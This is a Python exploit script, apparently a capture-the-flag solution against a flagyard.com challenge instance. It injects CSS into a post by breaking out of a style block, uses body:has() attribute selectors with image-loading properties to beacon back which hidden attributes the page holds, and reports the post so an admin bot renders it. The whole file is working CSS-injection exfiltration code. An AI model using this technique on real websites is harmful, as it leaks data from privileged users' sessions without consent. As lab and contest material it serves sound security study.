import requests, time, sys

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()
s.get(BASE + "/")

PROPS = ["background-image", "border-image-source", "-webkit-mask-image", "list-style-image"]

attrs = ["value","data-flag","data-secret","data-manifest","data-note","data-handler","data-internal",
         "data-courier","data-sender","data-ip","data-session","data-token","data-code","data-admin",
         "data-id","data-drop","data-owner","data-user","flag","manifest","note","title","alt",
         "data-file","data-handling","data-classification","data-real","data-true","data-payload",
         "data-reveal","data-content","aria-label","data-msg","data-message","href","name","action",
         "data-body","data-key","data-uuid","data-ref","data-info","data-details"]

def post_retry(**kwargs):
    for _ in range(5):
        try:
            return s.post(**kwargs)
        except Exception as e:
            print("retrying post due to", e)
            time.sleep(2)
    raise RuntimeError("failed")

def get_retry(url):
    for _ in range(5):
        try:
            return s.get(url, timeout=15)
        except Exception as e:
            print("retrying get due to", e)
            time.sleep(2)
    raise RuntimeError("failed")

def next_id():
    r = post_retry(url=BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    return int(r.headers["Location"].rsplit("/", 1)[-1])

def run_batch(batch):
    nid = next_id() + 1
    rules = []
    tags = []
    for i, a in enumerate(batch):
        prop = PROPS[i % len(PROPS)]
        rules.append(f'body:has(*[{a}]){{{prop}:url(/px/{nid}?hit={i}-{a})}}')
    css_inner = "".join(rules)
    payload = f'/* </style><style>{css_inner}</style><style> */ x{{color:red}}'
    r2 = post_retry(url=BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid, (got, nid)
    post_retry(url=BASE + "/report", data={"id": got})
    time.sleep(3)
    data = get_retry(f"{BASE}/post/{got}/views").json()
    hits = []
    for entry in data:
        b = entry["beacon"]
        if "?hit=" in b:
            hits.append(b.split("?hit=")[1])
    return hits

def main():
    batch_size = len(PROPS)
    for i in range(0, len(attrs), batch_size):
        batch = attrs[i:i+batch_size]
        hits = run_batch(batch)
        print("batch", batch, "-> hits:", hits)

if __name__ == "__main__":
    main()
